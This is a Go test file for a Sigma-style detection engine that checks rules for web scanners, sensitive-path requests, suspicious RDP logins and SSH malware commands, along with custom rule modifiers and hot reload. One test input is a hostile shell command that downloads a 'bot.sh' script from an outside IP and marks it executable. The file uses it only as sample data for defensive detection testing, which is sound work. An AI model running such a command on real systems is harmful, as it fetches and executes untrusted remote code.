package sigma

import (
	"encoding/base64"
	"os"
	"path/filepath"
	"testing"
)

func TestEmbeddedRulesEvaluate(t *testing.T) {
	eng, err := NewEngine("")
	if err != nil {
		t.Fatalf("NewEngine failed: %v", err)
	}
	if eng.RuleCount() < 4 {
		t.Fatalf("expected at least 4 embedded rules, got %d (warnings=%v)", eng.RuleCount(), eng.Warnings())
	}

	t.Run("web scanner", func(t *testing.T) {
		matches := eng.Evaluate(map[string]any{
			"protocol":      "https",
			"cs-User-Agent": "sqlmap/1.8.2",
			"cs-uri":        "/index.php?id=1",
		})
		if !hasRule(matches, "sigma-web-scanner-ua") {
			t.Errorf("expected sigma-web-scanner-ua match, got %+v", matches)
		}
	})

	t.Run("sensitive path", func(t *testing.T) {
		matches := eng.Evaluate(map[string]any{
			"protocol": "http",
			"cs-uri":   "/.git/config",
		})
		if !hasRule(matches, "sigma-web-sensitive-cve") {
			t.Errorf("expected sigma-web-sensitive-cve match, got %+v", matches)
		}
	})

	t.Run("ssh malware command", func(t *testing.T) {
		matches := eng.Evaluate(map[string]any{
			"protocol": "ssh",
			"command":  "wget http://203.0.113.1/bot.sh -O /tmp/b && chmod +x /tmp/b",
		})
		if !hasRule(matches, "sigma-ssh-telnet-malware-cmd") {
			t.Errorf("expected sigma-ssh-telnet-malware-cmd match, got %+v", matches)
		}
	})

	t.Run("rdp suspicious username", func(t *testing.T) {
		matches := eng.Evaluate(map[string]any{
			"protocol": "rdp",
			"username": "Administrator",
		})
		if !hasRule(matches, "sigma-rdp-suspicious") {
			t.Errorf("expected sigma-rdp-suspicious match, got %+v", matches)
		}
	})

	t.Run("benign event", func(t *testing.T) {
		matches := eng.Evaluate(map[string]any{
			"protocol":      "https",
			"cs-User-Agent": "Mozilla/5.0",
			"cs-uri":        "/about",
		})
		if len(matches) != 0 {
			t.Errorf("expected no matches for benign event, got %+v", matches)
		}
	})
}

func TestModifiersConditionAndHotReload(t *testing.T) {
	dir := t.TempDir()

	// Write an invalid YAML file that should be skipped with a warning.
	if err := os.WriteFile(filepath.Join(dir, "broken.yml"), []byte(":::not valid yaml::: ["), 0o600); err != nil {
		t.Fatalf("write broken yaml: %v", err)
	}

	eng, err := NewEngine(dir)
	if err != nil {
		t.Fatalf("NewEngine failed: %v", err)
	}
	if len(eng.Warnings()) == 0 {
		t.Errorf("expected warning for broken.yml")
	}

	// Add a new rule using startswith, endswith, all, base64, not, and "1 of selection*".
	ruleYAML := `
title: Custom Multi-Modifier Test
id: custom-mod-test
level: critical
detection:
  selection_a:
    cs-uri|startswith: "/api/"
    cs-uri|endswith: ".php"
  selection_b:
    payload|contains|all:
      - "alpha"
      - "beta"
  selection_b64:
    payload|base64: "secret-cmd"
  filter_local:
    c-ip: "127.0.0.1"
  condition: 1 of selection* and not filter_local
`
	if err := os.WriteFile(filepath.Join(dir, "custom.yml"), []byte(ruleYAML), 0o600); err != nil {
		t.Fatalf("write custom yaml: %v", err)
	}

	if err := eng.Reload(); err != nil {
		t.Fatalf("Reload failed: %v", err)
	}

	// Matches selection_a and not filtered
	if m := eng.Evaluate(map[string]any{"cs-uri": "/api/shell.php", "c-ip": "198.51.100.1"}); !hasRule(m, "custom-mod-test") {
		t.Errorf("expected match via selection_a, got %+v", m)
	}
	// Filtered out by filter_local
	if m := eng.Evaluate(map[string]any{"cs-uri": "/api/shell.php", "c-ip": "127.0.0.1"}); hasRule(m, "custom-mod-test") {
		t.Errorf("expected filter_local to exclude match")
	}
	// Matches selection_b (requires both alpha and beta)
	if m := eng.Evaluate(map[string]any{"payload": "alpha only", "c-ip": "198.51.100.1"}); hasRule(m, "custom-mod-test") {
		t.Errorf("expected contains|all not to match single token")
	}
	if m := eng.Evaluate(map[string]any{"payload": "alpha and beta", "c-ip": "198.51.100.1"}); !hasRule(m, "custom-mod-test") {
		t.Errorf("expected contains|all to match both tokens")
	}
	// Matches selection_b64
	b64 := base64.StdEncoding.EncodeToString([]byte("secret-cmd"))
	if m := eng.Evaluate(map[string]any{"payload": "run " + b64, "c-ip": "198.51.100.1"}); !hasRule(m, "custom-mod-test") {
		t.Errorf("expected base64 modifier to match")
	}
}

func hasRule(matches []Match, id string) bool {
	for _, m := range matches {
		if m.RuleID == id {
			return true
		}
	}
	return false
}
